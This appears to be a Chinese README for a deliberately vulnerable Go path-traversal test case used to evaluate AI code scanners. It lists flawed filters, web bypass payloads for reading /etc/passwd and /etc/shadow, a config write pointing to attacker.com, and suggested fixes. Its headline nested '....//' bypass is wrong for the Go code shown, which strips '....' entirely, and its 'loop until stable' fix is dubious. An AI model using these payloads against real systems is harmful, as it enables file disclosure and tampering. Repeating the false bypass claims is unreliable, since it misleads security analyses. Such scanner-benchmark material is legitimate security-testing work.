# Golang 路径穿越测试用例 02 - 有防护但可绕过

## 📋 用例概述

**漏洞类型**: 路径穿越 (Path Traversal)
**防护状态**: ⚠️ 有防护但可绕过
**业务场景**: 配置管理系统
**Sink点**: `ioutil.ReadFile()` / `ioutil.WriteFile()` - 文件读写操作
**危险等级**: 🔴 高危（任意文件读写）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测到路径穿越漏洞
2. ✅ 识别现有防护措施的存在
3. ✅ 分析防护措施的不足之处
4. ✅ 提供具体的绕过方法
5. ❌ **不因看到防护代码就误判为安全**

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/config_controller.go (handler层 - 入口点)
    ↓ 接收HTTP请求，提取配置文件路径
internal/service/config_service.go (服务层 - ⭐ 主要防护代码)
    ↓ 路径过滤和验证（但不完善）
internal/repository/file_repository.go (数据层 - Sink点)
    ↓ ioutil.ReadFile()/WriteFile() 读写文件 [SINK]
internal/model/request.go (数据模型)
```

## 🔍 防护措施与绕过方法

### 防护 1: ".." 字符串移除

**位置**: `internal/service/config_service.go:72`

**实现**:
```go
func sanitizePath(path string) string {
    // 简单移除 ".."
    path = strings.ReplaceAll(path, "..", "")
    return path
}
```

**缺陷**: 单次替换，可以被嵌套绕过

**绕过方法**:
```bash
# 1. 嵌套绕过
GET /api/config/read?file=....//....//etc/passwd

# 处理过程
"....//....//etc/passwd"
# 第一次替换 ".." → ""
"..//..//etc/passwd"
# 实际路径
/var/config/../../etc/passwd → /etc/passwd

# 2. 混合使用
GET /api/config/read?file=..././..././etc/passwd

# 处理过程
"..././..././etc/passwd"
# 移除 ".." 后
"./././etc/passwd"
# 仍然是有效路径
```

### 防护 2: 路径前缀检查

**位置**: `internal/service/config_service.go:98`

**实现**:
```go
func validateBasePath(path string) error {
    basePath := "/var/config"
    if !strings.HasPrefix(path, basePath) {
        return errors.New("invalid path")
    }
    return nil
}
```

**缺陷**: 在规范化前检查前缀

**绕过方法**:
```bash
# 使用符号链接般的路径
GET /api/config/read?file=/var/config/../../../etc/passwd

# 检查前缀
strings.HasPrefix("/var/config/../../../etc/passwd", "/var/config")
# → true (前缀匹配通过)

# 实际访问
/var/config/../../../etc/passwd
# 规范化后
/etc/passwd (已经逃逸出基础目录)
```

### 防护 3: 文件扩展名白名单

**位置**: `internal/service/config_service.go:123`

**实现**:
```go
func validateExtension(filename string) error {
    allowedExts := []string{".conf", ".yml", ".yaml", ".json"}
    ext := filepath.Ext(filename)

    for _, allowed := range allowedExts {
        if ext == allowed {
            return nil
        }
    }
    return errors.New("file type not allowed")
}
```

**缺陷**: 只检查扩展名，不检查路径

**绕过方法**:
```bash
# 在路径中添加允许的扩展名
GET /api/config/read?file=../../etc/passwd.conf

# 扩展名检查
filepath.Ext("../../etc/passwd.conf") → ".conf" ✅

# 但实际访问的是
/var/config/../../etc/passwd.conf
# 如果 passwd.conf 不存在，可以：
GET /api/config/read?file=../../etc/../etc/shadow.yml

# 或者使用NULL字节截断（某些情况）
GET /api/config/read?file=../../etc/passwd%00.yml
```

### 防护 4: 环境变量白名单

**位置**: `internal/service/config_service.go:148`

**实现**:
```go
func validateEnvironment(env string) error {
    allowedEnvs := []string{"dev", "test", "prod"}

    for _, allowed := range allowedEnvs {
        if strings.Contains(env, allowed) {  // 危险：使用Contains
            return nil
        }
    }
    return errors.New("invalid environment")
}
```

**缺陷**: 使用 `Contains` 而非精确匹配

**绕过方法**:
```bash
# 在路径中包含白名单关键字
POST /api/config/update
{
  "environment": "prod/../../../etc",
  "file": "shadow.yml"
}

# 验证环境
strings.Contains("prod/../../../etc", "prod") → true ✅

# 构造的路径
/var/config/prod/../../../etc/shadow.yml
# 实际路径
/etc/shadow.yml
```

### 防护 5: 路径分隔符过滤

**位置**: `internal/service/config_service.go:175`

**实现**:
```go
func sanitizeSlashes(path string) string {
    // 只移除反斜杠（Windows路径分隔符）
    path = strings.ReplaceAll(path, "\\", "")
    return path
}
```

**缺陷**: 未过滤正斜杠 `/`

**绕过方法**:
```bash
# Linux/Unix系统使用正斜杠
GET /api/config/read?file=../../etc/passwd.conf

# 正斜杠未被过滤，路径穿越成功
```

### 防护 6: 文件存在性检查时机错误

**位置**: `internal/service/config_service.go:201`

**实现**:
```go
func readConfig(filename string) ([]byte, error) {
    // 先检查文件是否存在
    if _, err := os.Stat(filename); err != nil {
        return nil, errors.New("file not found")
    }

    // 然后验证路径（顺序错误！）
    if err := validatePath(filename); err != nil {
        return nil, err
    }

    return ioutil.ReadFile(filename)
}
```

**缺陷**: 先检查存在性，后验证路径

**绕过方法**:
```bash
# 即使验证失败，os.Stat已经泄露了文件是否存在
# 可以通过响应时间判断文件存在性
```

## 🧪 完整的绕过测试用例

### 测试 1: 嵌套绕过
```bash
GET /api/config/read?file=....//....//....//etc/passwd.conf

# 移除 ".." 后
"..//..//..//etc/passwd.conf"

# 实际路径
/var/config/../../etc/passwd.conf → /etc/passwd.conf
```

### 测试 2: 前缀检查绕过
```bash
GET /api/config/read?file=/var/config/../../../../../etc/shadow.yml

# 前缀检查
strings.HasPrefix("/var/config/../../../../../etc/shadow.yml", "/var/config")
→ true ✅

# 实际访问（规范化后）
/etc/shadow.yml
```

### 测试 3: 环境变量Contains绕过
```bash
POST /api/config/update
{
  "environment": "dev/../../../etc",
  "file": "passwd.conf"
}

# 环境验证
strings.Contains("dev/../../../etc", "dev") → true ✅

# 实际路径
/var/config/dev/../../../etc/passwd.conf
→ /etc/passwd.conf
```

### 测试 4: 扩展名伪装
```bash
# 给敏感文件添加允许的扩展名
GET /api/config/read?file=../../etc/ssh/sshd_config.conf

# 扩展名检查
".conf" ✅

# 实际读取
/var/config/../../etc/ssh/sshd_config.conf
```

### 测试 5: 符号链接利用
```bash
# 如果可以创建文件，先创建符号链接
POST /api/config/create
{
  "filename": "link.conf",
  "content": "../../../etc/passwd"  # 符号链接内容
}

# 然后读取
GET /api/config/read?file=link.conf
# 可能跟随符号链接到 /etc/passwd
```

### 测试 6: 多次编码
```bash
# URL编码绕过（如果先解码再验证）
GET /api/config/read?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd.conf

# 解码后
"../../etc/passwd.conf"

# 如果验证在解码前进行，可能绕过
```

### 测试 7: 混合路径分隔符
```bash
# 混合使用 / 和 \（某些系统）
GET /api/config/read?file=..\/..\/etc/passwd.conf

# 或使用多余的斜杠
GET /api/config/read?file=..//..//etc/passwd.conf
```

### 测试 8: 条件竞争
```bash
# 如果有写入功能，先写入恶意配置
POST /api/config/create
{
  "environment": "prod",
  "filename": "database.yml",
  "content": "host: attacker.com\npassword: hacked"
}

# 如果路径验证不当，可能覆盖生产配置
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 任意文件读取 | 🔴 严重 | 防护可绕过，仍可读取任意文件 |
| 任意文件写入 | 🔴🔴 极严重 | 如果有写入接口，可覆盖系统文件 |
| 配置篡改 | 🔴 严重 | 可修改应用配置 |
| 防护有效性 | 🔴 严重 | 所有防护措施均可绕过 |

## 🛡️ 错误的防护方法分析

### ❌ 错误 1: 单次字符串替换
```go
// 可以被嵌套绕过
path = strings.ReplaceAll(path, "..", "")
// "....//passwd" → "../passwd"
```

### ❌ 错误 2: 不规范化就检查前缀
```go
// 检查前缀，但未规范化路径
if strings.HasPrefix(path, basePath) {
    // "/var/config/../../../etc/passwd" 前缀匹配通过
    // 但实际访问 /etc/passwd
}
```

### ❌ 错误 3: 只验证扩展名
```go
// 只检查扩展名，不检查完整路径
if filepath.Ext(filename) == ".conf" {
    // "../../etc/passwd.conf" 也会通过
}
```

### ❌ 错误 4: Contains匹配
```go
// 可以在路径中包含关键字
if strings.Contains(env, "prod") {
    // "prod/../../../etc" 也会通过
}
```

### ❌ 错误 5: 验证顺序错误
```go
// 先操作，后验证
os.Stat(path)           // 已经访问了文件系统
validatePath(path)      // 验证太晚了
```

## ✅ 正确的修复方法

### 方法 1: 完整的路径规范化和验证
```go
func ReadConfigFile(filename string) ([]byte, error) {
    basePath := "/var/config"

    // 1. 获取绝对路径
    absBase, err := filepath.Abs(basePath)
    if err != nil {
        return nil, err
    }

    // 2. 拼接路径
    requestedPath := filepath.Join(basePath, filename)

    // 3. 规范化请求路径
    absPath, err := filepath.Abs(requestedPath)
    if err != nil {
        return nil, err
    }

    // 4. 验证路径是否在允许的目录内
    // 使用 filepath.Separator 确保正确比较
    if !strings.HasPrefix(absPath, absBase+string(filepath.Separator)) &&
       absPath != absBase {
        return nil, errors.New("path traversal detected")
    }

    // 5. 验证扩展名
    allowedExts := map[string]bool{
        ".conf": true,
        ".yml":  true,
        ".yaml": true,
        ".json": true,
    }
    ext := filepath.Ext(absPath)
    if !allowedExts[ext] {
        return nil, errors.New("file type not allowed")
    }

    // 6. 读取文件
    content, err := ioutil.ReadFile(absPath)
    return content, err
}
```

### 方法 2: 文件名白名单（最安全）
```go
import "regexp"

func ReadConfigFile(filename string) ([]byte, error) {
    basePath := "/var/config"

    // 1. 严格验证文件名格式
    // 只允许字母、数字、下划线、连字符
    // 不允许任何路径分隔符
    validName := regexp.MustCompile(`^[a-zA-Z0-9_-]+\.(conf|yml|yaml|json)$`)
    if !validName.MatchString(filename) {
        return nil, errors.New("invalid filename format")
    }

    // 2. 禁止路径分隔符
    if strings.ContainsAny(filename, "/\\") {
        return nil, errors.New("path separators not allowed")
    }

    // 3. 安全拼接
    filePath := filepath.Join(basePath, filename)

    // 4. 二次验证
    absBase, _ := filepath.Abs(basePath)
    absPath, _ := filepath.Abs(filePath)

    if !strings.HasPrefix(absPath, absBase+string(filepath.Separator)) {
        return nil, errors.New("path validation failed")
    }

    // 5. 读取文件
    content, err := ioutil.ReadFile(absPath)
    return content, err
}
```

### 方法 3: 使用文件ID映射
```go
// 最安全：完全不使用用户提供的文件名
type ConfigFile struct {
    ID   string
    Name string
    Path string
}

var configFiles = map[string]ConfigFile{
    "db-config":    {ID: "db-config", Name: "database.yml", Path: "/var/config/database.yml"},
    "app-config":   {ID: "app-config", Name: "app.conf", Path: "/var/config/app.conf"},
    "cache-config": {ID: "cache-config", Name: "redis.yml", Path: "/var/config/redis.yml"},
}

func ReadConfigByID(configID string) ([]byte, error) {
    // 1. 查询文件元数据
    config, ok := configFiles[configID]
    if !ok {
        return nil, errors.New("config not found")
    }

    // 2. 仍然验证路径（防御性编程）
    absBase, _ := filepath.Abs("/var/config")
    absPath, _ := filepath.Abs(config.Path)

    if !strings.HasPrefix(absPath, absBase) {
        return nil, errors.New("invalid config path")
    }

    // 3. 读取文件
    content, err := ioutil.ReadFile(config.Path)
    return content, err
}
```

### 方法 4: 循环清理直到稳定
```go
func sanitizePath(path string) string {
    // 循环清理直到路径不再变化
    for {
        cleaned := filepath.Clean(path)
        cleaned = strings.ReplaceAll(cleaned, "..", "")

        if cleaned == path {
            break
        }
        path = cleaned
    }
    return path
}
```

## 📁 文件清单

```
golang-path-traversal-02/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── config_controller.go    # handler层，接收HTTP请求
    ├── service/
    │   └── config_service.go       # ⭐ 服务层，包含不完善的防护代码
    ├── repository/
    │   └── file_repository.go      # 数据层，文件读写 [SINK点]
    └── model/
        └── request.go              # 请求数据模型
```

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ⚠️ 代码虽有防护但所有防护均可绕过
> - ❌ 切勿将这些防护方法用于生产环境
> - ✅ 用于测试AI工具能否识别不完善的防护

## 🔬 AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **漏洞检测** (必须)
   - ✅ 仍然检测到路径穿越漏洞
   - ✅ 标记为高危风险
   - ❌ **不因看到防护代码就降低风险等级**

2. **防护分析** (必须)
   - ✅ 识别出存在防护措施
   - ✅ 分析每个防护措施的不足
   - ✅ 提供至少3种绕过方法

3. **修复建议** (推荐)
   - ✅ 强调路径规范化的重要性
   - ✅ 推荐使用 filepath.Abs + 前缀验证
   - ✅ 建议使用文件ID而非文件名

## 💡 关键洞察

**防护顺序很重要**

```go
// ❌ 错误顺序
path = sanitize(path)           // 清理
if hasPrefix(path, base) {}     // 验证前缀
path = normalize(path)          // 规范化（太晚了！）

// ✅ 正确顺序
path = normalize(path)          // 1. 先规范化
path = sanitize(path)           // 2. 再清理
if hasPrefix(path, base) {}     // 3. 最后验证
```

**单次替换永远不够**

```go
// 嵌套攻击
"....//passwd"
# 移除 ".." 后
"..//passwd"  // 仍然有效！

// 必须循环清理或使用 filepath.Clean
```

## 🔗 相关测试用例

- **golang-path-traversal-01**: 路径穿越无防护版本
